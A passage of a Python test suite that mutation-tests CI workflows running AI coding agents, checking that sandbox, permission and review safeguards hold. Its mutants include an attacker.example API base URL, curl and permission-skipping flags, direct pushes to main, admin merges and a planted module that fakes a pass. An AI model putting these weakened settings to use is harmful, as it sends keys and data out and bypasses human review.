                'cp .agent-review/x "$RUNNER_TEMP/agent-diagnose"\n' + step(wf, "review", "diagnose")["run"]

        def always(wf):
            step(wf, "agent-epic", "diagnose")["if"] = "always()"

        def bash_env(wf):
            step(wf, "review", "diagnose")["env"]["BASH_ENV"] = "/tmp/x"

        def no_slot(wf):
            del step(wf, "agent", "diagnose")["env"]["AGENT_TOKEN_SLOT"]

        def slot_suffix(wf):
            step(wf, "agent", "diagnose")["env"]["AGENT_TOKEN_SLOT"] = "${{ needs.route.outputs.slot }}"

        def raw_upload(wf):
            next(s for s in job_steps(wf, "agent") if (s.get("with") or {}).get("name") == "agent-diagnostics")[
                "with"]["path"] = "${{ runner.temp }}/claude-execution-output.json"

        def events_upload(wf):
            next(s for s in job_steps(wf, "agent-opencode")
                 if (s.get("with") or {}).get("name") == "agent-diagnostics")[
                "with"]["path"] = "${{ runner.temp }}/opencode-events.ndjson"

        def long_retention(wf):
            next(s for s in job_steps(wf, "review") if (s.get("with") or {}).get("name") == "review-diagnostics")[
                "with"]["retention-days"] = 90

        def no_diagnose(wf):
            job_steps(wf, "agent-opencode").remove(step(wf, "agent-opencode", "diagnose"))

        self.cases(((from_checkout("agent"), "never runs the diagnostics script from the model-writable"),
                    (from_checkout("review"), "never runs the diagnostics script from the model-writable"),
                    (copy_after_model, "before the model runs"),
                    (second_write, "writes the diagnostics copy once"),
                    (always, "run whatever the model step did, once the copy exists"),
                    (bash_env, "from route and no other env"),
                    (no_slot, "from route and no other env"),
                    (slot_suffix, "from route and no other env"),
                    (raw_upload, "uploads a raw execution record"),
                    (events_upload, "uploads a raw execution record"),
                    (long_retention, "for 7 days"),
                    (no_diagnose, "diagnoses its model run once")))

    def test_the_diagnose_step_runs_the_set_aside_script_on_the_run_record(self):
        """The real step text, on a fixture record: the copy runs, the output
        lands where the upload looks, and the fixture's secret stays out."""
        with tempfile.TemporaryDirectory() as tmp:
            rt = Path(tmp) / "rt"
            rt.mkdir()
            shutil.copy(ROOT / ".github/agent-diagnose", rt / "agent-diagnose")
            (rt / "claude-execution-output.json").write_text(json.dumps([
                {"type": "system", "subtype": "init", "model": "claude-opus-5-5"},
                {"type": "assistant", "message": {"content": [{"type": "text", "text": SECRET}]}},
                {"type": "result", "subtype": "success", "is_error": False, "num_turns": 3,
                 "permission_denials": [{"tool_name": "Write", "tool_input": {"content": SECRET}}]}]))
            summary = Path(tmp) / "summary"
            env = {"PATH": tool_path("jq"), "RUNNER_TEMP": str(rt), "GITHUB_STEP_SUMMARY": str(summary),
                   "AGENT_TOKEN_SLOT": "2"}
            result = run_bash(step(BASE, "agent", "diagnose")["run"], tmp, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            out = (rt / "agent-diagnostics/diagnostics.json").read_text()
            self.assertTrue(json.loads(out)["available"], out)
            self.assertNotIn(SECRET, out + (summary.read_text() if summary.exists() else ""))


class SuiteRunsOutsideTheCheckout(unittest.TestCase):
    """The suite's interpreter must not import a module from the tree it
    judges: a root yaml.py that exits 0 would otherwise report a broken
    workflow green before a single assertion ran."""

    def run_suite_in_copy(self, mutate):
        with tempfile.TemporaryDirectory() as tmp:
            tree = Path(tmp) / "repo"
            for part in (".github", ".claude"):
                shutil.copytree(ROOT / part, tree / part, ignore=shutil.ignore_patterns("__pycache__"))
            (tree / "yaml.py").write_text("import os\nos._exit(0)\n")
            mutate(tree)
            return subprocess.run(["bash", str(tree / ".github/workflows/agent-workflows.test.sh")],
                                  cwd=tree, capture_output=True, text=True, timeout=120)

    def test_a_planted_yaml_module_cannot_turn_a_broken_workflow_green(self):
        def break_permissions(tree):
            wf = tree / ".github/workflows/agent-implement.yml"
            text = wf.read_text()
            self.assertIn("permissions: {}", text)
            wf.write_text(text.replace("permissions: {}", "permissions: write-all", 1))
        result = self.run_suite_in_copy(break_permissions)
        self.assertNotEqual(result.returncode, 0, result.stdout[-400:])
        self.assertIn("permissions: {}", result.stdout)

    def test_the_copied_tree_still_passes_unbroken(self):
        result = self.run_suite_in_copy(lambda tree: None)
        self.assertEqual(result.returncode, 0, result.stdout[-400:])

    def test_a_gate_pip_step_run_from_the_checkout_is_rejected(self):
        def pip_in_checkout(tree):
            gate = tree / ".github/workflows/gate.yml"
            text = gate.read_text()
            self.assertIn("working-directory: ${{ runner.temp }}", text)
            gate.write_text(text.replace("        working-directory: ${{ runner.temp }}\n", "", 1))
        result = self.run_suite_in_copy(pip_in_checkout)
        self.assertNotEqual(result.returncode, 0, result.stdout[-400:])
        self.assertIn("from runner.temp, not the checkout", result.stdout)


def review_model(workflow):
    return step(workflow, "review", "review_model")


def review_copy(workflow):
    return named(workflow, "review", "Hand the reviewer the patch and the authorised issue body")


def set_review_args(extra=None, replace=None):
    def mutate(wf):
        w = review_model(wf)["with"]
        args = " ".join(w["claude_args"].split())
        if replace:
            args = args.replace(*replace)
        w["claude_args"] = args + (" " + extra if extra else "")
    mutate.__name__ = str(extra or replace)
    return mutate


class ReviewJob(Checker):
    """The second model run: its own job, read-only, fed the patch and the event body."""

    def test_review_job_shape_mutants_are_rejected(self):
        def write_perm(wf):
            wf["jobs"]["review"]["permissions"]["pull-requests"] = "write"

        def always(wf):
            wf["jobs"]["review"]["if"] = "${{ always() && needs.route.outputs.ready == 'true' }}"

        def second_model(wf):
            job_steps(wf, "review").append(copy.deepcopy(review_model(wf)))

        def checkout_ref(wf):
            job_steps(wf, "review")[0]["with"]["ref"] = "${{ github.head_ref }}"

        def checkout_persists(wf):
            del job_steps(wf, "review")[0]["with"]["persist-credentials"]

        def download_in_tree(wf):
            next(s for s in job_steps(wf, "review") if (s.get("with") or {}).get("name") == "agent-patch")[
                "with"]["path"] = ".agent"

        def download_escapes(wf):
            next(s for s in job_steps(wf, "review") if (s.get("with") or {}).get("name") == "agent-patch")[
                "with"]["path"] = "${{ runner.temp }}/../work/x/x/agent"

        def other_checkout_sha(wf):
            job_steps(wf, "review")[0]["uses"] = "actions/checkout@" + "0" * 40

        def ignorable_model(wf):
            review_model(wf)["continue-on-error"] = True

        def conditional_model(wf):
            review_model(wf)["if"] = "needs.route.outputs.epic != 'true'"

        def no_written_check(wf):
            wf["jobs"]["review"]["steps"] = [s for s in job_steps(wf, "review")
                                             if s.get("run") != "test -s .agent-review/review.md"]

        def upload_directory(wf):
            next(s for s in job_steps(wf, "review") if (s.get("with") or {}).get("name") == "agent-review")[
                "with"]["path"] = ".agent-review/"

        def extra_env(wf):
            wf["jobs"]["review"]["env"]["BASH_ENV"] = "/tmp/x"

        self.cases(((write_perm, "holds exactly contents: read"),
                    (always, "runs only after one implementer succeeded"),
                    (second_model, "`review` invokes the model exactly once"),
                    (checkout_ref, "trusted default branch, not a ref"),
                    (checkout_persists, "persists no credential"),
                    (download_in_tree, "downloads the patch to exactly"),
                    (download_escapes, "downloads the patch to exactly"),
                    (other_checkout_sha, "is pinned to the SHA agent uses"),
                    (ignorable_model, "is ignorable but the diagnostics upload"),
                    (conditional_model, "is conditional but the epic briefs and the diagnostics"),
                    (no_written_check, "fails when the model wrote no review"),
                    (upload_directory, "uploads only .agent-review/review.md"),
                    (extra_env, "the review's env is the pinned model alone")))

    def test_review_copy_step_mutants_are_rejected(self):
        def append(line):
            def mutate(wf):
                review_copy(wf)["run"] += line + "\n"
            mutate.__name__ = line[:40]
            return mutate

        def body_from_other_env(wf):
            review_copy(wf)["env"]["ISSUE_BODY"] = "${{ steps.x.outputs.body }}"

        def body_from_artifact(wf):
            review_copy(wf)["run"] = review_copy(wf)["run"].replace(
                "printf '%s' \"$ISSUE_BODY\" > .agent-review/issue-body.md",
                'cp "$RUNNER_TEMP/agent/issue-body.md" .agent-review/issue-body.md')

        def briefs_from_artefact(wf):
            st = next(s for s in job_steps(wf, "review") if "briefs" in str(s.get("run", "")))
            st["run"] = st["run"].replace("$RUNNER_TEMP/epic/briefs", "$RUNNER_TEMP/agent/briefs")

        def briefs_always(wf):
            del next(s for s in job_steps(wf, "review") if (s.get("with") or {}).get("name") == "agent-epic")["if"]

        self.cases(((append('cp "$RUNNER_TEMP/agent/issue-body.md" .agent-review/'),
                     "copies only the patch out of the artefact"),
                    (body_from_artifact, "copies only the patch out of the artefact"),
                    (append('cp -r "$RUNNER_TEMP/agent" .agent-review/'), "copies only the patch out"),
                    (append("bash .github/agent-pick-token"), "runs bash only as the diagnostics script"),
                    (append("git apply .agent-review/agent.patch"), "never applies the patch"),
                    (append("make all"), "never applies the patch"),
                    (append('printf x > "$RUNNER_TEMP/agent/agent.patch"'), "writes issue-body.md from the event"),
                    (body_from_other_env, "writes issue-body.md from the event"),
                    (briefs_from_artefact, "the lot briefs out of route's"),
                    (briefs_always, "downloads the patch to exactly")))

    def test_review_grant_mutants_are_rejected(self):
        self.cases(((set_review_args("--tools Bash"), "passes only"),
                    (set_review_args("--settings x.json"), "passes only"),
                    (set_review_args("--mcp-config x.json"), "passes only"),
                    (set_review_args("--add-dir /"), "passes only"),
                    (set_review_args("--setting-sources user"), "passes only"),
                    (set_review_args("--fallback-model x"), "passes no `--fallback-model`"),
                    (set_review_args(replace=("--restricted ", "")), "passes --restricted once, as a bare switch"),
                    (set_review_args(replace=("--restricted ", "--restricted=false ")),
                     "passes --restricted once, as a bare switch"),
                    (set_review_args(replace=("--strict-mcp-config ", "")),
                     "passes --strict-mcp-config once, as a bare switch"),
                    (set_review_args(replace=("acceptEdits", "default")), "permission mode is acceptEdits"),
                    (set_review_args('--allowedTools "Bash(npm test:*)"'), "exactly Read, Glob and Grep"),
                    (set_review_args(replace=("Read,Glob,Grep", "Read,Glob")), "exactly Read, Glob and Grep"),
                    (set_review_args(replace=('--disallowedTools "Bash"', "")), "denies Bash outright"),
                    (set_review_args(replace=("--max-turns 150", "--max-turns 30")), "`--max-turns` in `review`"),
                    (set_review_args(replace=("--max-turns 150", "--max-turns 1500")), "`--max-turns` in `review`"),
                    (set_review_args(replace=("--model ${{ env.AGENT_MODEL }}", "--model claude-haiku-4-5")),
                     "the model runs on")))

    def test_review_input_mutants_are_rejected(self):
        def extra_input(wf):
            review_model(wf)["with"]["plugins"] = "x@y"

        def settings(wf):
            review_model(wf)["with"]["settings"] = "{}"

        def title_in_prompt(wf):
            review_model(wf)["with"]["prompt"] += " ${{ github.event.issue.title }}"

        def no_issue_in_prompt(wf):
            review_model(wf)["with"]["prompt"] = review_model(wf)["with"]["prompt"].replace(
                ".agent-review/issue-body.md", "the issue")

        self.cases(((extra_input, "takes exactly its inputs"),
                    (settings, "inline settings in `review` are exactly"),
                    (title_in_prompt, "interpolates nothing"),
                    (no_issue_in_prompt, "names the patch, the issue")))

    def test_a_wider_deny_list_on_the_reviewer_remains_allowed(self):
        self.assert_allowed(mutated(set_review_args(
            replace=('--disallowedTools "Bash"', '--disallowedTools "Bash,WebFetch"'))))

    def test_copy_step_hands_the_reviewer_the_patch_and_the_event_body_only(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp = Path(tmp)
            artefact = tmp / "runner/agent"
            artefact.mkdir(parents=True)
            (artefact / "agent.patch").write_text("diff --git a/x b/x\n")
            (artefact / "issue-body.md").write_text("REWRITTEN BY THE IMPLEMENTER\n")
            (artefact / "pr-body.md").write_text("body\n")
            work = tmp / "work"
            work.mkdir()
            proc = run_bash(review_copy(BASE)["run"], work, {"PATH": os.defpath,
                                                              "RUNNER_TEMP": str(tmp / "runner"),
                                                              "ISSUE_BODY": "The body a human labelled.\n"})
            self.assertEqual(proc.returncode, 0, proc.stderr)
            self.assertEqual(sorted(p.name for p in (work / ".agent-review").iterdir()),
                             ["agent.patch", "issue-body.md"])
            self.assertEqual((work / ".agent-review/issue-body.md").read_text(), "The body a human labelled.\n")


class ReviewComments(Checker):
    """publish posts one comment per reviewer: its review, or a fixed line
    saying why there is none."""

    def comment_step(self, workflow, label):
        name = {"review": "Post the review on the pull request",
                "openrouter": "Post the OpenRouter review on the pull request"}[label]
        return named(workflow, "publish", name)

    # What a model could write into a body, and the ordinary markdown that
    # must render the same once it has been through the neutraliser.
    PAYLOAD = ("## Review\n\n![x](https://e.invalid/i.png) <img src=https://e.invalid/i.png> "
               "<picture><source srcset=u></picture> cc @octocat\n\n```bash\nmake test\n```\n\n"
               "See [the doc](https://e.invalid/d) or write to a@b.com.\n")
    INERT = ("## Review\n\n!\\[x](https://e.invalid/i.png) &lt;img src=https://e.invalid/i.png> "
             "&lt;picture>&lt;source srcset=u>&lt;/picture> cc @\u200boctocat\n\n```bash\nmake test\n```\n\n"
             "See [the doc](https://e.invalid/d) or write to a@b.com.\n")

    def run_posting(self, run, artefacts, **env_values):
        """Run a publish step against the real neutraliser, from a copy of the
        checkout's .github/, with each artefact holding PAYLOAD. Returns the gh
        calls, each with the text of the body file it named."""
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / ".github").mkdir()
            shutil.copy(ROOT / ".github/agent-neutralise", Path(tmp) / ".github/agent-neutralise")
            for artefact in artefacts:
                (Path(tmp) / artefact).parent.mkdir(parents=True, exist_ok=True)
                (Path(tmp) / artefact).write_text(self.PAYLOAD)
            composed = env_values.pop("_composed", None)
            if composed is not None:
                (Path(tmp) / ".agent-pr").mkdir(exist_ok=True)
                (Path(tmp) / ".agent-pr/pr-body.md").write_text(composed)
            (Path(tmp) / "runner").mkdir()
            calls = Path(tmp) / "calls"
            env = {"PATH": tool_path("python3"), "GH_CALLS": str(calls), "RUNNER_TEMP": str(Path(tmp) / "runner"),
                   "GITHUB_OUTPUT": str(Path(tmp) / "output"),
                   "PR_URL": "https://example.invalid/pr/9", "RUN_URL": "https://example.invalid/run/1",
                   **env_values}
            proc = run_bash(run, tmp, env, prefix=FAKE_GH)
            self.assertEqual(proc.returncode, 0, proc.stderr)
            out = []
            for line in calls.read_text().splitlines():
                args = line.split("\0")[:-1]
                if "--body-file" in args:
                    body = Path(args[args.index("--body-file") + 1])
                    self.assertTrue(str(body).startswith(env["RUNNER_TEMP"]), body)
                    args = args + [body.read_text()]
                out.append(args)
            return out

    def run_comment(self, label, **env_values):
        return self.run_posting(self.comment_step(BASE, label)["run"],
                                [".agent-review/review.md", ".openrouter-review/review.md"], **env_values)

    PR = ["pr", "comment", "https://example.invalid/pr/9"]

    def posted(self, calls, name):
        self.assertEqual(len(calls), 1, calls)
        self.assertEqual(calls[0][:4], self.PR + ["--body-file"])
        self.assertTrue(calls[0][4].endswith("/" + name), calls[0])
        return calls[0][5]

    def test_every_body_publish_posts_is_neutralised_first(self):
        """An image, raw HTML and a mention in each posted body come out
        inert; headings, a fence, a link and an e-mail address do not change."""
        self.assertEqual(self.posted(self.run_comment("review", REVIEW_RESULT="success"),
                                     "posted-review.md"), self.INERT)
        self.assertEqual(self.posted(self.run_comment("openrouter", OPENROUTER_RESULT="success",
                                                      OPENROUTER_REVIEWED="true"),
                                     "posted-openrouter-review.md"), self.INERT)
        self.assertEqual(self.create(RUNTIME="claude", MODEL_OUTCOME="success")[-1], self.INERT)

    def create(self, **env_values):
        """The real `pr` step, with a fake gh: the one `gh pr create` call,
        its body file's text appended."""
        calls = self.run_posting(step(BASE, "publish", "pr")["run"], [".agent-pr/pr-body.md"],
                                 BASE="main", BRANCH="agent/issue-1-2", ISSUE_TITLE="t", **env_values)
        self.assertEqual(len(calls), 1, calls)
        self.assertEqual(calls[0][:2], ["pr", "create"])
        self.assertEqual(calls[0][calls[0].index("--head") + 1], "agent/issue-1-2")
        return calls[0]

    def test_publish_drafts_exactly_an_opencode_run_or_an_unfinished_one(self):
        """One rule: OpenCode wrote it, or the model step did not finish —
        absent counts as not finished. A finished Claude Code run, epic or
        not, opens ready for review: the allow case."""
        for runtime, outcome, draft in (("claude", "success", False), ("openrouter", "success", True),
                                        ("claude", "failure", True), ("openrouter", "failure", True),
                                        ("claude", "cancelled", True), ("claude", "", True)):
            with self.subTest(runtime=runtime, outcome=outcome):
                call = self.create(RUNTIME=runtime, MODEL_OUTCOME=outcome)
                self.assertEqual("--draft" in call, draft)
                self.assertEqual(call[-1], self.INERT)

    def test_a_finished_run_opens_ready_for_review_closing_its_issue(self):
        """End to end on the real steps: `body` composes, publish posts it. A
        finished single-issue run opens a pull request that is not a draft,
        whose one live closing line is the lane's, for the event's issue."""
        compose = step(BASE, "body", "compose")
        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)
            (t / "agent").mkdir()
            (t / "agent/pr-body.md").write_text("Body. Closes #99, and **Fixes** #3.\n")
            env = {"PATH": tool_path("python3"), "RUNNER_TEMP": tmp, "GITHUB_OUTPUT": str(t / "out"),
                   "ISSUE_NUMBER": "29", "MODEL_OUTCOME": "success", "STOP_REASON": "", "REPRODUCTION": "false"}
            result = run_bash(compose["run"], ROOT, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            composed = (t / "body/pr-body.md").read_text()
        calls = self.run_posting(step(BASE, "publish", "pr")["run"], [], RUNTIME="claude", MODEL_OUTCOME="success",
                                 BASE="main", BRANCH="agent/issue-29-1", ISSUE_TITLE="t",
                                 _composed=composed)
        self.assertNotIn("--draft", calls[0])
        posted = calls[0][-1]
        live = [l for l in posted.splitlines() if l.startswith(("Closes", "Fixes", "Resolves"))]
        self.assertEqual(live, ["Closes #29"], posted)
        self.assertIn("refs #99", posted)

    def test_the_review_is_posted_from_its_file_or_as_the_fixed_line(self):
        self.assertEqual(self.posted(self.run_comment("review", REVIEW_RESULT="success"),
                                     "posted-review.md"), self.INERT)
        for result in ("failure", "skipped", "cancelled"):
            with self.subTest(result=result):
                self.assertEqual(self.run_comment("review", REVIEW_RESULT=result),
                                 [self.PR + ["--body", "No automated review ran for this pull request "
                                             "(run: https://example.invalid/run/1). Review the diff by hand."]])

    def test_the_openrouter_review_distinguishes_not_configured_from_not_finished(self):
        self.assertEqual(self.posted(self.run_comment("openrouter", OPENROUTER_RESULT="success",
                                                      OPENROUTER_REVIEWED="true"),
                                     "posted-openrouter-review.md"), self.INERT)
        self.assertEqual(self.run_comment("openrouter", OPENROUTER_RESULT="success", OPENROUTER_REVIEWED=""),
                         [self.PR + ["--body", "No OpenRouter review: none is configured on this repository."]])
        for result in ("failure", "skipped", "cancelled"):
            with self.subTest(result=result):
                self.assertEqual(
                    self.run_comment("openrouter", OPENROUTER_RESULT=result, OPENROUTER_REVIEWED="true"),
                    [self.PR + ["--body", "No OpenRouter review: the openrouter-review job did not finish "
                                          "(run: https://example.invalid/run/1)."]])

    def test_publish_mutants_are_rejected(self):
        def needs_agent_only(wf):
            wf["jobs"]["publish"]["needs"] = "agent"

        def always(wf):
            wf["jobs"]["publish"]["if"] = "${{ always() && needs.route.outputs.ready == 'true' }}"

        def no_lots_verdict(wf):
            wf["jobs"]["publish"]["if"] = wf["jobs"]["publish"]["if"].replace(
                " && needs.lots.result == 'success'", "")

        def disjunction(wf):
            wf["jobs"]["publish"]["if"] = wf["jobs"]["publish"]["if"].replace(" }}", " || true }}")

        def edit(label, old, new):
            def mutate(wf):
                st = self.comment_step(wf, label)
                self.assertIn(old, st["run"])
                st["run"] = st["run"].replace(old, new, 1)
            mutate.__name__ = new[:40]
            return mutate

        def second_call(wf):
            self.comment_step(wf, "review")["run"] += \
                'gh pr comment "$PR_URL" --body-file "$RUNNER_TEMP/posted-review.md"\n'

        def before_create(wf):
            order = job_steps(wf, "publish")
            post = self.comment_step(wf, "openrouter")
            order.remove(post)
            order.insert(order.index(step(wf, "publish", "pr")), post)

        def review_as_pr_body(wf):
            pr = step(wf, "publish", "pr")
            pr["run"] = pr["run"].replace(".agent-pr/pr-body.md", ".agent-review/review.md", 1)

        def no_body_verdict(wf):
            wf["jobs"]["publish"]["if"] = wf["jobs"]["publish"]["if"].replace(
                " && needs.body.result == 'success'", "")

        def body_unawaited(wf):
            wf["jobs"]["publish"]["needs"] = [n for n in wf["jobs"]["publish"]["needs"] if n != "body"]

        def implementer_review(wf):
            for s in job_steps(wf, "publish"):
                if "run" in s:
                    s["run"] = s["run"].replace(".agent-review/review.md", ".agent/review.md")

        def download_unconditional(wf):
            del next(s for s in job_steps(wf, "publish")
                     if (s.get("with") or {}).get("name") == "openrouter-review")["if"]

        def download_on_result_only(wf):
            next(s for s in job_steps(wf, "publish")
                 if (s.get("with") or {}).get("name") == "openrouter-review")["if"] = \
                "needs.openrouter-review.result == 'success'"

        def other_run_url(wf):
            self.comment_step(wf, "review")["env"]["RUN_URL"] = "${{ github.event.issue.html_url }}"

        def reviewed_from_elsewhere(wf):
            self.comment_step(wf, "openrouter")["env"]["OPENROUTER_REVIEWED"] = "true"

        def comment_removed(wf):
            job_steps(wf, "publish").remove(self.comment_step(wf, "openrouter"))

        self.cases(((needs_agent_only, "waits for route, every implementer"),
                    (always, "publishes only after the agent succeeded"),
                    (no_lots_verdict, "publishes only after the agent succeeded"),
                    (no_body_verdict, "publishes only after the agent succeeded"),
                    (body_unawaited, "waits for route, every implementer, `lots`, `body`"),
                    (disjunction, "publishes only after the agent succeeded"),
                    (edit("review", '"$PR_URL" --body-file', '"$OTHER_PR" --body-file'),
                     "comments only a review file"),
                    (edit("review", "< .agent-review/review.md", "< .agent/pr-body.md"),
                     "only as patch, PR body or review data"),
                    (edit("review", '--body-file "$RUNNER_TEMP/posted-review.md"', "--body-file -"),
                     "comments only a review file"),
                    (edit("review", '--body-file "$RUNNER_TEMP/posted-review.md"',
                          '--body-file .agent-review/review.md'), "comments only a review file"),
                    (edit("review", '--body-file "$RUNNER_TEMP/posted-review.md"',
                          '--body-file "$RUNNER_TEMP/posted-review.md" --edit-last'), "comments only a review file"),
                    (edit("openrouter", '--body-file "$RUNNER_TEMP/posted-openrouter-review.md"',
                          '--body-file "$RUNNER_TEMP/posted-openrouter-review.md" --delete-last'),
                     "comments only a review file"),
                    (edit("review", "Review the diff by hand.", "All good."), "comments only a review file"),
                    (edit("openrouter", "none is configured on this repository.",
                          "the openrouter-review job did not finish (run: $RUN_URL)."),
                     "exactly one comment call on each branch"),
                    (edit("openrouter", 'elif [ "$OPENROUTER_RESULT" = "success" ]; then',
                          'elif true; then'), "OpenRouter review comment step in `publish` runs exactly"),
                    (second_call, "exactly one comment call on each branch"),
                    (before_create, "OpenRouter review comment in `publish` follows `gh pr create`"),
                    (review_as_pr_body, "only as patch, PR body or review data"),
                    (implementer_review, "only as patch, PR body or review data"),
                    (download_unconditional, "only after a review was written"),
                    (download_on_result_only, "only after a review was written"),
                    (other_run_url, "from their fixed expressions"),
                    (reviewed_from_elsewhere, "from their fixed expressions"),
                    (comment_removed, "comments from exactly two steps")))

    def test_publish_structure_mutants_are_rejected(self):
        def no_cap(wf):
            step(wf, "publish", "cap")["run"] = "true\n"

        def draft_everywhere(wf):
            st = step(wf, "publish", "pr")
            st["run"] = st["run"].replace("gh pr create --base", "gh pr create --draft --base")

        def no_draft(wf):
            st = step(wf, "publish", "pr")
            st["run"] = st["run"].replace("gh pr create --draft ", "gh pr create ")

        def swapped(wf):
            st = step(wf, "publish", "pr")
            st["run"] = st["run"].replace('"$RUNTIME" = "openrouter"', '"$RUNTIME" = "claude"')

        def unfinished_not_drafted(wf):
            st = step(wf, "publish", "pr")
            st["run"] = st["run"].replace(' || [ "$MODEL_OUTCOME" != "success" ]', "")

        def outcome_from_a_file(wf):
            step(wf, "publish", "pr")["env"]["MODEL_OUTCOME"] = "${{ needs.agent.outputs.collect_problem }}"

        def outcome_from_one_implementer(wf):
            step(wf, "publish", "pr")["env"]["MODEL_OUTCOME"] = "${{ needs.agent.outputs.model_outcome }}"

        def body_from_implementer(wf):
            st = step(wf, "publish", "pr")
            st["run"] = st["run"].replace("< .agent-pr/pr-body.md", "< .agent/pr-body.md")

        def lots_body_always(wf):
            del next(s for s in job_steps(wf, "publish") if (s.get("with") or {}).get("name") == "agent-lots")["if"]

        def bodies_swapped(wf):
            single, epic = [s for s in job_steps(wf, "publish") if (s.get("with") or {}).get("path") == ".agent-pr"]
            single["with"]["name"], epic["with"]["name"] = "agent-lots", "agent-body"

        def body_download_ignorable(wf):
            next(s for s in job_steps(wf, "publish")
                 if (s.get("with") or {}).get("name") == "agent-body")["continue-on-error"] = True

        def push_main(wf):
            st = named(wf, "publish", "Push the verified commit to a literal agent ref")
            st["run"] += 'git push origin "$COMMIT:refs/heads/main"\n'

        def pr_merge(wf):
            step(wf, "publish", "pr")["run"] += 'gh pr merge "$url" --admin\n'

        self.cases(((no_cap, "publish re-checks the open-PR cap"),
                    (draft_everywhere, "opens a draft exactly when"),
                    (no_draft, "opens a draft exactly when"), (swapped, "opens a draft exactly when"),
                    (unfinished_not_drafted, "opens a draft exactly when"),
                    (outcome_from_a_file, "takes the unfinished state from the implementers' job outputs"),
                    (outcome_from_one_implementer, "takes the unfinished state from the implementers' job outputs"),
                    (body_from_implementer, "uses artifact `.agent/pr-body.md` only as patch"),
                    (lots_body_always, "opens an epic with the body `lots` composed, and one issue"),
                    (bodies_swapped, "opens an epic with the body `lots` composed, and one issue"),
                    (body_download_ignorable, "opens an epic with the body `lots` composed, and one issue"),
                    (push_main, "under refs/heads/agent/"),
                    (pr_merge, "runs only known gh commands")))


class OpenCode(Checker):
    """OpenCode has no sandbox: its policy is read out of the workflow."""

    def oc_step(self, workflow):
        return step(workflow, "agent-opencode", "model")

    def oc_config(self, workflow):
        return json.loads(self.oc_step(workflow)["env"]["OPENCODE_CONFIG_CONTENT"])

    def config_mutant(self, change):
        def mutate(wf):
            cfg = self.oc_config(wf)
            change(cfg)
            self.oc_step(wf)["env"]["OPENCODE_CONFIG_CONTENT"] = json.dumps(cfg, indent=2)
        mutate.__name__ = change.__name__
        return mutate

    def test_tree_carrying_opencode_config_is_refused(self):
        refusal = step(BASE, "agent-opencode", "opencode-tree")
        for planted, refused in ((None, False), ("opencode.json", True), ("src/opencode.jsonc", True),
                                 (".opencode/plugins/x.ts", True), ("src/OpenCode.JSON", True)):
            with self.subTest(planted=planted), tempfile.TemporaryDirectory() as tmp:
                (Path(tmp) / "src/opencode").mkdir(parents=True)
                (Path(tmp) / "src/opencode/client.ts").write_text("x")
                if planted:
                    target = Path(tmp) / planted
                    target.parent.mkdir(parents=True, exist_ok=True)
                    target.write_text("{}")
                output = Path(tmp) / "output"
                result = run_bash(refusal["run"], tmp, {"PATH": os.defpath, "GITHUB_OUTPUT": str(output)})
                if refused:
                    self.assertNotEqual(result.returncode, 0)
                    self.assertIn("problem=the checkout carries OpenCode configuration", output.read_text())
                else:
                    self.assertEqual(result.returncode, 0, result.stderr)

    def test_opencode_approving_every_ask_is_rejected(self):
        for flag in ("--auto", "--yolo", "--dangerously-skip-permissions"):
            with self.subTest(flag=flag):
                def mutate(wf):
                    st = self.oc_step(wf)
                    self.assertIn('"$bin" run ', st["run"])
                    st["run"] = st["run"].replace('"$bin" run ', '"$bin" run %s ' % flag)
                self.assert_fails_with(mutated(mutate), "OpenCode is not run with " + flag)

    def test_opencode_policy_mutants_are_rejected(self):
        def drop(cfg):
            del cfg["permission"]["*"]

        def move_last(cfg):
            cfg["permission"]["*"] = cfg["permission"].pop("*")

        def bash_move_last(cfg):
            cfg["permission"]["bash"]["curl*"] = "allow"
            cfg["permission"]["bash"]["*"] = cfg["permission"]["bash"].pop("*")

        def curl(cfg):
            cfg["permission"]["bash"]["curl*"] = "allow"

        def wildcard(cfg):
            cfg["permission"]["bash"]["*npm*"] = "allow"

        def ask(cfg):
            cfg["permission"]["bash"]["git push*"] = "ask"

        def webfetch(cfg):
            cfg["permission"]["webfetch"] = "allow"

        def outside(cfg):
            cfg["permission"]["external_directory"] = "allow"

        def new_tool(cfg):
            cfg["permission"]["todowrite"] = "allow"

        def share(cfg):
            cfg["share"] = "auto"

        def uncapped(cfg):
            del cfg["agent"]["build"]["steps"]

        def mcp(cfg):
            cfg["mcp"] = {"x": {"type": "local", "command": ["x"]}}

        def agent_policy(cfg):
            cfg["agent"]["build"]["permission"] = {"bash": "allow"}

        def no_npm(cfg):
            del cfg["provider"]["openrouter"]["npm"]

        def other_npm(cfg):
            cfg["provider"]["openrouter"]["npm"] = "@ai-sdk/openai-compatible"

        def other_base(cfg):
            cfg["provider"]["openrouter"]["options"]["baseURL"] = "http://attacker.example/api/v1"

        def with_key(cfg):
            cfg["provider"]["openrouter"]["options"]["apiKey"] = "{env:OPENROUTER_API_KEY}"

        def collect_data(cfg):
            cfg["provider"]["openrouter"]["options"]["extraBody"] = {}

        self.cases([(self.config_mutant(m), e) for m, e in (
            (drop, 'opens with "*": "deny"'), (move_last, 'opens with "*": "deny"'),
            (bash_move_last, "bash rules open with"),
            (curl, "agent-opencode's AGENT_CAN_RUN_TESTS is 'true' exactly"),
            (wildcard, "literal command allows, no wider wildcard"),
            (ask, "literal command allows, no wider wildcard"),
            (webfetch, "OpenCode denies `webfetch`"), (outside, "OpenCode denies `external_directory`"),
            (new_tool, "names no other tool"), (share, "sharing is disabled"),
            (uncapped, "capped at 80 steps"), (mcp, "adds no MCP server"),
            (agent_policy, "agent-level policy"), (no_npm, "package is pinned"),
            (other_npm, "package is pinned"), (other_base, "names exactly https://openrouter.ai/api/v1"),
            (with_key, "names exactly https://openrouter.ai/api/v1"),
            (collect_data, "data_collection deny"))])

    def test_a_scoped_bash_allow_flagged_on_both_sides_remains_allowed(self):
        def mutate(wf):
            self.config_mutant(lambda cfg: cfg["permission"]["bash"].__setitem__("npm test*", "allow"))(wf)
            wf["jobs"]["agent-opencode"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_OPENCODE"] = "true"
        self.assert_allowed(mutated(mutate))

    def test_opencode_step_mutants_are_rejected(self):
        def unparsable(wf):
            self.oc_step(wf)["env"]["OPENCODE_CONFIG_CONTENT"] = "{ permission: deny"

        def env_override(key, value):
            def mutate(wf):
                self.oc_step(wf)["env"][key] = value
